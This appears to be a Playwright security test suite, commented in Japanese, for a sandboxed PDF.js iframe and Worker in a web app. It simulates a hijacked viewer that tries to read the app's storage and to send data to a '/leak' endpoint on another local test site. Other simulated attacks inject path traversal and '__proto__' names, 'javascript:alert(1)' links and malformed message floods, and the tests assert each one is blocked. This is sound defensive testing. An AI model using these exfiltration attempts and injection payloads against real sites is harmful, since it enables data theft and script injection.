import { expect, type Frame, type Page, test, type Worker } from '@playwright/test';
import type { Picture } from '../../apps/web/test/support/pdf-page.tsx';
import { loadPdfPage, startBuiltApp, startHijackedApp } from './support/built.ts';
import * as pdfs from './support/pdfs.ts';
import { type RecordingServer, startOtherSite } from './support/server.ts';
import { visit } from './support/visit.ts';

// PDF.js が乗っ取られ、部屋の中で好きなコードを動かせるとみなして、本物の部屋から外へ出ようとする。
// 送る方法の 1 つずつは、同じ CSP と HTML の部屋で room.spec.ts と room-attack.spec.ts が試す

let other: RecordingServer;
let app: RecordingServer | undefined;

test.beforeEach(async () => {
  other = await startOtherSite();
});
test.afterEach(async () => {
  await Promise.all([app?.stop(), other.stop()]);
});

async function enter(page: Page, server: RecordingServer): Promise<void> {
  app = server;
  await visit(page, server.url);
  await loadPdfPage(page);
}

const open = (page: Page, pdf: Buffer) =>
  page.evaluate((bytes) => window.pdfPage.open(bytes), pdf.toString('base64'));

async function openRoom(page: Page): Promise<[Frame, Worker]> {
  expect(await open(page, pdfs.pages(1))).toBe(1);
  const room = page.frames().find((frame) => frame !== page.mainFrame());
  const [worker] = page.workers();
  if (!room || !worker) throw new Error('部屋がない');
  return [room, worker];
}

test('本物の部屋と Worker から、アプリの持ち物にも、外にも届かない', async ({ page }) => {
  const built = await startBuiltApp();
  await enter(page, built);
  await page.evaluate(async () => {
    document.cookie = 'app=1';
    localStorage.setItem('app', '1');
    await new Promise((resolve) => {
      indexedDB.open('app').onsuccess = resolve;
    });
  });
  const [room, worker] = await openRoom(page);

  const reached = await room.evaluate(async () => {
    const attempt = async (action: () => unknown) => {
      try {
        return String(await action());
      } catch {
        return '断られた';
      }
    };
    const database = (factory: IDBFactory) =>
      new Promise((resolve, reject) => {
        const request = factory.open('app');
        request.onsuccess = resolve;
        request.onerror = reject;
      });
    return {
      origin,
      parent: await attempt(() => parent.document.title),
      cookie: await attempt(() => document.cookie || Promise.reject(new Error())),
      localStorage: await attempt(() => localStorage.length),
      indexedDB: await attempt(() => database(indexedDB)),
      caches: await attempt(() => caches.keys()),
    };
  });
  expect(reached).toEqual({
    origin: 'null',
    parent: '断られた',
    cookie: '断られた',
    localStorage: '断られた',
    indexedDB: '断られた',
    caches: '断られた',
  });
  const fromWorker = await worker.evaluate(
    () =>
      new Promise<string>((resolve) => {
        try {
          const request = indexedDB.open('app');
          request.onsuccess = () => {
            resolve('開けた');
          };
          request.onerror = () => {
            resolve('断られた');
          };
        } catch {
          resolve('断られた');
        }
      }),
  );
  expect(fromWorker).toBe('断られた');

  for (const url of [`${other.url}/leak`, `${built.url}/leak`]) {
    await page.evaluate(() => {
      window.pdfPage.close();
    });
    await expect.poll(() => page.workers()).toEqual([]);
    const [frame, thread] = await openRoom(page);
    await thread.evaluate((target) => fetch(target, { mode: 'no-cors' }).catch(() => null), url);
    await frame.evaluate(async (target) => {
      await fetch(target, { mode: 'no-cors' }).catch(() => null);
      new Image().src = target;
      const form = document.createElement('form');
      form.action = target;
      document.body.append(form);
      form.submit();
      try {
        window.open(target);
      } catch {
        // 断り方は、ブラウザで違う
      }
      location.href = target;
    }, url);
  }
  await page.request.get(`${other.url}/last`);
  expect(other.requests).toEqual(['/last']);
  expect(built.requests).not.toContain('/leak');
});

test('乗っ取られた部屋の返事は、決めた形のものだけを使う', async ({ page }) => {
  // 頼んで受け取ったものを、リンクの行き先に書いて返す
  const code = `
    const names = ['cMapUrl/H.bcmap', 'cMapUrl/H.bcmap', '/index.html', '../index.html', '__proto__', 'constructor'];
    const got = [];
    addEventListener('message', ({ ports: [port] }) => {
      if (!port) return;
      parent.postMessage({ type: 'opened', pages: 7 }, '*');
      port.onmessage = ({ data }) => {
        if (data.type === 'open') {
          port.postMessage({ type: 'need', name: { toString: 1 } });
          for (const name of names) port.postMessage({ type: 'need', name });
        } else if (data.type === 'file') {
          got.push(data.bytes ? 'o' : 'x');
          if (got.length === names.length) port.postMessage({ type: 'opened', pages: 1 });
        } else {
          const link = (url, box = [0, 0, 1, 1]) => ({ url, box });
          createImageBitmap(new ImageData(4, 4)).then((image) => port.postMessage({
            type: 'drawn', image, incomplete: 'x',
            links: [
              link('https://example.com/' + got.join('')),
              link('javascript:alert(1)'), link(' JavaScript:alert(1)'), link('https:'), link(5), null,
              link('https://example.com/out', [-5, -5, 1, 1]), link('https://example.com/nan', [0, 0, NaN, 1]),
              link('https://example.com/wide', [-1, 0.5, 9, 9]),
            ],
          }));
        }
      };
    });
  `;
  await enter(page, await startHijackedApp(code));

  // 形の違う頼みが 1 つでもあれば、開くのをやめる
  expect(await open(page, pdfs.pages(1))).toBe('broken');
  await expect(page.locator('iframe')).toHaveCount(0);

  await app?.stop();
  await enter(page, await startHijackedApp(code.replace(/^.*toString: 1.*$/m, '')));
  expect(await open(page, pdfs.pages(1))).toBe(1);
  const drawn = (await page.evaluate(() => window.pdfPage.draw())) as Picture;
  expect(drawn.incomplete).toBe(false);
  expect(drawn.links).toEqual([
    { url: 'https://example.com/oxxxxx', box: [0, 0, 1, 1] },
    { url: 'https://example.com/wide', box: [0, 0.5, 1, 0.5] },
  ]);
});

for (const [name, answer] of [
  ['絵ではないもの', `{ type: 'drawn', image: { width: 1, height: 1 }, links: [] }`],
  ['知らない形', `{ type: 'run', code: 'alert(1)' }`],
  ['空', `null`],
  ['頼んでいないもの', `{ type: 'opened', pages: 1 }`],
  ['長すぎる名前', `{ type: 'need', name: 'x'.repeat(100_000) }`],
] as const) {
  test(`乗っ取られた部屋の、形の違う返事は使わない: ${name}`, async ({ page }) => {
    const code = `addEventListener('message', ({ ports: [port] }) => {
      if (port) port.onmessage = ({ data }) => {
        port.postMessage(data.type === 'open' ? { type: 'opened', pages: 1 } : ${answer});
      };
    });`;
    await enter(page, await startHijackedApp(code));

    expect(await open(page, pdfs.pages(1))).toBe(1);
    expect(await page.evaluate(() => window.pdfPage.draw())).toBe('broken');
    await expect(page.locator('iframe')).toHaveCount(0);
  });
}

for (const [name, message] of [
  ['ファイルの頼み', `{ type: 'need', name: 'x' }`],
  ['知らない形', `{ type: 'run' }`],
  ['頼んでいない返事', `{ type: 'failed', reason: 'broken' }`],
] as const) {
  test(`開いた後に送り続ける部屋は、頼みごとがなくても捨てる: ${name}`, async ({ page }) => {
    const code = `addEventListener('message', ({ ports: [port] }) => {
      if (port) port.onmessage = ({ data }) => {
        if (data.type !== 'open') return;
        port.postMessage({ type: 'opened', pages: 1 });
        setInterval(() => {
          for (let count = 0; count < 100; count += 1) port.postMessage(${message});
        });
      };
    });`;
    await enter(page, await startHijackedApp(code));

    expect(await open(page, pdfs.pages(1))).toBe(1);

    await expect(page.locator('iframe')).toHaveCount(0);
    expect(await page.evaluate(() => window.pdfPage.draw())).toBe('broken');
  });
}
